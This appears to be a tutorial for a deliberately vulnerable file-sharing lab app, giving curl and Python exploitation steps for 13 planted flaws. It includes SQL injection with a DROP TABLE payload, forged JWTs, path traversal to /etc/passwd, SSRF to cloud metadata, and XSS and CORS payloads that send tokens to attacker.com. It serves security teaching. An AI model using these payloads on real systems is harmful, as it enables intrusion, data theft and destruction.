# Penetration Testing Guide: Vulnerable File Sharing Platform

A step-by-step tutorial for discovering and exploiting the 13 intentional vulnerabilities in this application.

**⚠️ WARNING**: This guide is for educational purposes only. Only test on systems you own or have permission to test.

---

## Table of Contents

1. [Initial Setup](#initial-setup)
2. [Tools You'll Need](#tools-youll-need)
3. [Authentication & Authorization Vulnerabilities](#authentication--authorization-vulnerabilities)
4. [Server-Side Vulnerabilities](#server-side-vulnerabilities)
5. [Injection Flaws](#injection-flaws)
6. [Business Logic Flaws](#business-logic-flaws)
7. [Challenge Scenarios](#challenge-scenarios)
8. [Quick Reference](#quick-reference)

---

## Initial Setup

### Step 1: Start the Application

The application is already running on `http://localhost:5000`. If not, start it with:

```bash
uvicorn main:app --host 0.0.0.0 --port 5000 --reload
```

### Step 2: Create Test Accounts

Register a few accounts to test with:

```bash
curl -X POST http://localhost:5000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username": "testuser1", "password": "password123", "email": "test1@example.com"}'

curl -X POST http://localhost:5000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username": "testuser2", "password": "password456", "email": "test2@example.com"}'
```

Save the returned JWT tokens for testing.

### Step 3: Open Browser Developer Tools

Press `F12` to open developer tools for inspecting network requests, localStorage, and exposed secrets.

---

## Tools You'll Need

- **curl** - Command-line HTTP requests
- **Burp Suite Community** - Intercept/modify requests
- **Browser DevTools** - Inspect requests, view localStorage
- **Python** - Write exploitation scripts
- **jq** - JSON parsing

---

## Authentication & Authorization Vulnerabilities

### Vulnerability 1: Exposed Hardcoded Secrets in Client-Side Code

**What it is**: API credentials are hardcoded in JavaScript files.

**How to find it**:
1. Open Developer Tools (F12) → Sources
2. Find `static/js/app.js`
3. Search for `API_KEY` or `hardcoded`
4. You'll see: `const API_KEY = 'hardcoded_api_key_abc123'` and `API_SECRET = 'super_secret_key_12345'`

**Why it's bad**: Anyone viewing source code can steal your API keys and impersonate the app.

**Exploitation**:
```bash
curl http://localhost:5000/api/files \
  -H "X-API-Key: hardcoded_api_key_abc123"
```

---

### Vulnerability 2: MD5 Password Hashing (Cryptographically Broken)

**What it is**: Passwords are hashed with MD5, which can be instantly reversed.

**How to find it**:
1. Register a user with password `test123`
2. MD5 hashes are in the database
3. MD5 hashes can be looked up instantly on md5.com or cracked with hashcat

**Why it's bad**: MD5 is broken. Millions of MD5 hashes are pre-computed in rainbow tables.

**Exploitation**:
```bash
echo -n "password" | md5sum
# 5f4dcc3b5aa765d61d8327deb882cf99

# Look it up on https://md5.com
# Instantly shows: "password"
```

---

### Vulnerability 3: Broken JWT - "None" Algorithm Accepted

**What it is**: The JWT library accepts tokens with "none" algorithm (no signature).

**How to find it**:
1. Go to jwt.io
2. Create a token with `alg: "none"` and `payload: {"user_id": 1, "username": "admin", "is_admin": true}`
3. Leave signature blank
4. Use the token to access admin endpoints

**Why it's bad**: Anyone can create fake tokens that the app accepts as valid.

**Exploitation**:
```bash
# Create an unsigned admin token at jwt.io
TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjogMSwgInVzZXJuYW1lIjogImFkbWluIiwgImlzX2FkbWluIjogdHJ1ZX0."

curl -X GET http://localhost:5000/api/admin/users \
  -H "Authorization: Bearer $TOKEN"
```

---

### Vulnerability 4: Hardcoded JWT Secret Key

**What it is**: The JWT secret is hardcoded as `super_secret_key_12345`.

**How to find it**:
Search source code for `SECRET_KEY` or check `main.py`.

**Why it's bad**: Anyone with this secret can forge valid tokens for any user.

**Exploitation**:
```python
import jwt

secret = "super_secret_key_12345"
payload = {
    "user_id": 1,
    "username": "admin",
    "is_admin": True
}

token = jwt.encode(payload, secret, algorithm="HS256")
print(f"Forged token: {token}")

# Use: curl -H "Authorization: Bearer {token}" http://localhost:5000/api/admin/users
```

---

### Vulnerability 5: No Authorization Checks on Admin Endpoints

**What it is**: Admin endpoints don't verify if the user is actually an admin.

**How to find it**:
1. Create a regular user account
2. Try accessing `GET /api/admin/users`
3. It works even though you're not an admin

**Why it's bad**: Any authenticated user can perform admin actions.

**Exploitation**:
```bash
# Login as a regular user
TOKEN=$(curl -s -X POST http://localhost:5000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username": "hacker1", "password": "pass123", "email": "hack@test.com"}' | grep -o '"token":"[^"]*"' | cut -d'"' -f4)

# Access admin endpoint as regular user
curl -X GET http://localhost:5000/api/admin/users \
  -H "Authorization: Bearer $TOKEN"

# Works! No admin check on the endpoint.
```

---

### Vulnerability 6: Insecure Direct Object Reference (IDOR) - File Access

**What it is**: Users can access other users' files by changing the file ID.

**How to find it**:
1. Create two user accounts
2. As User 1, upload a file (note file ID)
3. As User 2, access it: `GET /api/files/{file_id}`

**Why it's bad**: Users can read each other's private files.

**Exploitation**:
```bash
# As User 1, upload a secret file
TOKEN1="user1_token_here"
FILE_ID=$(curl -s -X POST http://localhost:5000/api/files/upload \
  -H "Authorization: Bearer $TOKEN1" \
  -F "file=@secret.txt" | grep -o '"id":[0-9]*' | grep -o '[0-9]*')

# As User 2, read User 1's file
TOKEN2="user2_token_here"
curl -X GET "http://localhost:5000/api/files/$FILE_ID" \
  -H "Authorization: Bearer $TOKEN2"

# You get the file even though it belongs to User 1!
```

---

### Vulnerability 7: User Enumeration via Forgot-Password

**What it is**: The forgot-password endpoint reveals whether a username exists through different responses.

**How to find it**:
```bash
# Valid user - returns reset_token
curl -X POST "http://localhost:5000/api/auth/forgot-password?username=testuser1"
# Returns: reset_token and email hint

# Invalid user - different response
curl -X POST "http://localhost:5000/api/auth/forgot-password?username=fakeuserxyz"
# Returns: generic message with null token
```

**Why it's bad**: Attackers can enumerate valid usernames and brute-force password resets.

**Exploitation**:
```bash
# Enumerate users
for user in admin testuser1 testuser2; do
  RESPONSE=$(curl -s -X POST "http://localhost:5000/api/auth/forgot-password?username=$user")
  if echo "$RESPONSE" | grep -q "reset_token"; then
    echo "User exists: $user"
  fi
done
```

---

## Server-Side Vulnerabilities

### Vulnerability 8: CORS Misconfiguration

**What it is**: The app allows requests from ANY origin with credentials.

**How to find it**:
1. Open DevTools → Network
2. Check response headers
3. See: `Access-Control-Allow-Origin: *` with credentials allowed

**Why it's bad**: Malicious websites can steal your data using JavaScript.

**Exploitation**:
```html
<!-- attacker.com -->
<script>
fetch('http://localhost:5000/api/auth/user-info/1', {
  credentials: 'include',
  headers: {'Authorization': 'Bearer ' + localStorage.getItem('token')}
})
.then(r => r.json())
.then(data => fetch('http://attacker.com/steal', {method: 'POST', body: JSON.stringify(data)}))
</script>
```

---

### Vulnerability 9: SSRF (Server-Side Request Forgery)

**What it is**: Users can make the server fetch any URL, including internal services.

**How to find it**:
Look for `POST /api/files/fetch-from-url?url=<url>` endpoint.

**Why it's bad**: Attackers can scan internal networks, access cloud metadata, or attack other servers.

**Exploitation**:
```bash
# Fetch server's own homepage
curl -X POST "http://localhost:5000/api/files/fetch-from-url?url=http://localhost:5000/" \
  -H "Authorization: Bearer $TOKEN"

# In production, could access:
# - AWS metadata: http://169.254.169.254/latest/meta-data/
# - Internal databases: http://localhost:6379 (Redis)
# - Private APIs: http://internal.company.com/admin
```

---

## Injection Flaws

### Vulnerability 10: SQL Injection in Search

**What it is**: The search endpoint concatenates user input directly into SQL queries.

**How to find it**:
```bash
curl "http://localhost:5000/api/search?query=test' OR '1'='1" \
  -H "Authorization: Bearer $TOKEN"
# Returns unexpected results
```

**Why it's bad**: Attackers can read, modify, or delete all database data.

**Exploitation**:
```bash
# Extract all users
curl "http://localhost:5000/api/search?query=' UNION SELECT username, password, email FROM users--" \
  -H "Authorization: Bearer $TOKEN"

# Delete data
curl "http://localhost:5000/api/search?query='; DROP TABLE files;--" \
  -H "Authorization: Bearer $TOKEN"
```

---

### Vulnerability 11: XSS (Cross-Site Scripting) in Comments

**What it is**: Comment content is not sanitized before being displayed.

**How to find it**:
1. Add a comment: `<img src=x onerror="alert('XSS')">`
2. View the file - JavaScript executes

**Why it's bad**: Attackers can steal cookies, tokens, or perform actions as other users.

**Exploitation**:
```bash
FILE_ID=1
curl -X POST "http://localhost:5000/api/comments/$FILE_ID" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"content": "<img src=x onerror=\"fetch(\"http://attacker.com/steal?token=\" + document.querySelector(\"[data-token]\").innerHTML)\">"}'

# When other users view the comment, their tokens are stolen
```

---

### Vulnerability 12: Path Traversal in File Download

**What it is**: The file download endpoint accepts file paths without validation.

**How to find it**:
```bash
curl "http://localhost:5000/api/files/download/path?path=../../../../etc/passwd" \
  -H "Authorization: Bearer $TOKEN"
```

**Why it's bad**: Attackers can download any file from the server.

**Exploitation**:
```bash
# Download system files
curl "http://localhost:5000/api/files/download/path?path=../../../../etc/passwd"

# Download application files
curl "http://localhost:5000/api/files/download/path?path=main.py"

# Download database
curl "http://localhost:5000/api/files/download/path?path=users.db"
```

---

## Business Logic Flaws

### Vulnerability 13: Privilege Escalation Without Authorization

**What it is**: Any authenticated user can elevate themselves to admin.

**How to find it**:
```bash
curl -X POST "http://localhost:5000/api/admin/elevate/{user_id}" \
  -H "Authorization: Bearer $TOKEN"
```

**Why it's bad**: Users can become admins and access sensitive functionality.

**Exploitation**:
```bash
# As a regular user, elevate yourself
curl -X POST "http://localhost:5000/api/admin/elevate/3" \
  -H "Authorization: Bearer $TOKEN"

# Now you have admin access
curl "http://localhost:5000/api/admin/users" \
  -H "Authorization: Bearer $TOKEN"
```

---

## Challenge Scenarios

### Challenge 1: Become an Admin

**Goal**: Gain admin privileges without an official admin account.

**Approach**:
1. Register a new user
2. Use privilege escalation (Vuln #13) to become admin
3. Access `/api/admin/users` and see all users

**Success**: Admin access granted.

---

### Challenge 2: Read Another User's Private File

**Goal**: Access a file belonging to a different user.

**Approach**:
1. Create two accounts (User 1 and User 2)
2. As User 1, upload a private file (note file ID)
3. As User 2, use IDOR (Vuln #6) to access it
4. Call `GET /api/files/{file_id}` with User 2's token

**Success**: You read User 1's private file.

---

### Challenge 3: Extract All Database Passwords

**Goal**: Use SQL injection to get all user passwords.

**Approach**:
1. Find the search endpoint
2. Use SQL injection (Vuln #10): `' UNION SELECT username, password_hash FROM users--`
3. Crack MD5 hashes online

**Success**: You have plaintext passwords for all users.

---

### Challenge 4: Forge a JWT Token

**Goal**: Create a fake JWT token that the app accepts.

**Approach**:
1. Use the hardcoded secret (Vuln #4): `super_secret_key_12345`
2. Create a JWT with `is_admin: true`
3. Use it to access admin endpoints

**Success**: You have admin access with a forged token.

---

### Challenge 5: Exploit SSRF to Access Internal Services

**Goal**: Use SSRF to access something internal.

**Approach**:
1. Find `/api/files/fetch-from-url?url=<url>` endpoint
2. Try fetching internal URLs
3. Extract sensitive data

**Success**: Retrieved internal data via SSRF.

---

### Challenge 6: Steal User Data via XSS

**Goal**: Inject JavaScript that steals user tokens when viewed.

**Approach**:
1. Create malicious comment with XSS payload (Vuln #11)
2. Get other users to view it
3. Their tokens are sent to your server

**Success**: You steal tokens from other users.

---

## Quick Reference

| # | Vulnerability | Type | Severity | Method |
|---|---|---|---|---|
| 1 | Hardcoded Secrets | Auth | Critical | Browser source code |
| 2 | MD5 Hashing | Auth | Critical | Rainbow tables |
| 3 | JWT "None" Algorithm | Auth | Critical | jwt.io |
| 4 | Hardcoded JWT Secret | Auth | Critical | Source code |
| 5 | No Admin Authorization | Auth | Critical | Call endpoints |
| 6 | IDOR - File Access | Auth | High | Change file IDs |
| 7 | User Enumeration | Auth | Medium | Forgot-password |
| 8 | CORS Misconfiguration | Server | High | Check headers |
| 9 | SSRF | Server | Critical | URL parameter |
| 10 | SQL Injection | Injection | Critical | Search endpoint |
| 11 | XSS in Comments | Injection | High | Malicious comment |
| 12 | Path Traversal | Injection | High | File download |
| 13 | Privilege Escalation | Logic | Critical | Elevate endpoint |

---

## Tips for Success

1. **Document findings**: Screenshot and note each vulnerability
2. **Create test accounts**: Use multiple accounts to test IDOR
3. **Use Burp Suite**: Intercept requests to see exact payloads
4. **Check errors**: They reveal table structure and SQL info
5. **Enumerate systematically**: Try IDs 1-50, common usernames
6. **Save tokens**: Reuse them to save time on registration
7. **Read the source**: More useful than fuzzing
8. **Think like an attacker**: What would break this?

Good luck! 🔓

